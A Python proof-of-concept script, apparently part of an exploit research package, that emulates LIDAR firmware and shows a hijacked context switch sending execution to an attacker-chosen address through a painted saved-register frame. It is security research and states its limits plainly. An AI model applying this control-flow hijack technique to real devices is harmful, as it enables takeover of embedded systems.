#!/usr/bin/env python3
"""CONTEXT-SWITCH TRANSFER DEMO (Addendum 6) — LK8167 LIDAR build.

Executes the firmware's OWN arm_context_switch (0x41E18EFC) against a
painted saved-context frame and shows PC transferring to the painted value.

Observation semantics: the success hook fires on ARRIVAL at the painted
marker address (PC == painted value). Instruction-effect completion is
NOT verified by this demo — that is the composed demo's store-effect
check (composed_chain_demo.py, *0x45fff000 = 0xc0ffee10).

What is REAL (binary code, executed instruction-for-instruction):
  - arm_context_switch 0x41E18EFC: stm r3,{r4-r11,ip,sp,lr}^ / str r3,[r0] /
    ldm r1,{r4-r11,ip,sp,lr}^ / bx lr
  - the restored LR comes from memory the sparse-FILL paint controls

What the harness supplies (as the real scheduler would at 0x41e19b14):
  - r0 = &old_thread->arch_sp (points at a benign frame here)
  - r1 = pointer to the new thread's SAVED register frame in its stack
    (this is the memory the paint overwrites: all 12 words = paint value)

NOT claimed: that the on-device tick preemption occurs at the right moment,
or that a specific thread's frame is in the paint band at that moment.
Claimed and demonstrated: the transfer STEP (restore-from-painted-memory ->
bx lr -> PC=attacker value) works through the binary's own code, for both
ARM (0x44FFF060) and Thumb (0x44FFF061) paint values.

Run:  python3 context_switch_transfer_demo.py
"""
import struct
from unicorn import Uc, UC_ARCH_ARM, UC_MODE_ARM, UcError
from unicorn.arm_const import UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_PC, UC_ARM_REG_SP
from unicorn.unicorn_const import UC_HOOK_CODE

BASE = 0x41E00000
CODE_LEN = 0x34000
SWITCH    = 0x41E18EFC   # arm_context_switch (ARM)
OLD_SLOT  = 0x44002000   # &old_thread->arch_sp
NEW_FRAME = 0x44010000   # new thread's saved frame (in the paint band)
LOAD_BASE = 0x44000000

def run_case(paint_value, thumb):
    pl = open(__file__.replace('context_switch_transfer_demo.py',
                               'images/lidar/lk_a.bin'), 'rb').read()[0x200:0x200+0x33d38]
    uc = Uc(UC_ARCH_ARM, UC_MODE_ARM)
    uc.mem_map(BASE, CODE_LEN)
    uc.mem_write(BASE, pl)
    uc.mem_map(LOAD_BASE, 0x45000000 - LOAD_BASE)
    uc.mem_map(0x46000000, 0x1000)

    # old thread: benign frame with identity values
    uc.mem_write(OLD_SLOT, struct.pack('<I', 0x440000d4))
    for k, v in enumerate(range(0x11111114, 0x11111120)):
        uc.mem_write(0x440000d4 + 4*k, struct.pack('<I', v))
    # new thread's saved frame: PAINTED (12 words {r4-r11,ip,sp,lr})
    for k in range(12):
        uc.mem_write(NEW_FRAME + 4*k, struct.pack('<I', paint_value))
    # stage-2 marker at the paint target
    tgt = paint_value & ~1
    uc.mem_write(tgt, b'\x42\x20' if thumb else b'\x42\x00\xa0\xe3')

    state = {'hit': False, 'pc': None}
    def hook_code(uc, addr, size, ud):
        if addr == tgt:
            state['hit'] = True
            state['pc'] = hex(uc.reg_read(UC_ARM_REG_PC))
            uc.emu_stop()
    uc.hook_add(UC_HOOK_CODE, hook_code, begin=BASE, end=BASE + CODE_LEN)
    uc.hook_add(UC_HOOK_CODE, hook_code, begin=tgt, end=tgt + 4)

    uc.reg_write(UC_ARM_REG_SP, 0x44019000)
    uc.reg_write(UC_ARM_REG_R0, OLD_SLOT)
    uc.reg_write(UC_ARM_REG_R1, NEW_FRAME)
    err = None
    try:
        uc.emu_start(SWITCH, 0, count=1000)
    except UcError as e:
        err = str(e)
    return {'paint': hex(paint_value), 'executed_at_target': state['hit'],
            'pc_at_target': state['pc'], 'final_pc': hex(uc.reg_read(UC_ARM_REG_PC)),
            'error': err}

if __name__ == '__main__':
    import json
    results = [run_case(0x44FFF060, False),   # ARM stage-2
               run_case(0x44FFF061, True)]    # Thumb stage-2 (interworking)
    print(json.dumps(results, indent=2))
    ok = all(r['executed_at_target'] for r in results)
    print('TRANSFER DEMONSTRATED VIA REAL CONTEXT-SWITCH CODE' if ok
          else 'TRANSFER FAILED')
